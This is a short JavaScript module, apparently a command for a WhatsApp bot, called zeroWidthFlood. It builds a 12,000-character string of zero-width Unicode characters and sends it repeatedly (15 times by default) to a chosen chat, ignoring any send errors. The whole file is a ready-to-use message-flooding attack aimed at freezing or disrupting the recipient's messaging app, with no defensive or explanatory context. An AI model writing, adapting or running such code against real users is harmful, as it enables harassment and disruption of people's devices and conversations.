// zeroWidthFlood - every zero-width character, densely packed
const zw = ['\u200B','\u200C','\u200D','\u2060','\uFEFF'];
module.exports = async function zeroWidthFlood(sock, jid, n = 15) {
  let s = ''; for (let k = 0; k < 12000; k++) s += zw[k % 5];
  let sent = 0;
  for (let i = 0; i < n; i++) { try { await sock.sendMessage(jid, { text: s }); sent++; } catch {} }
  return { sent };
};
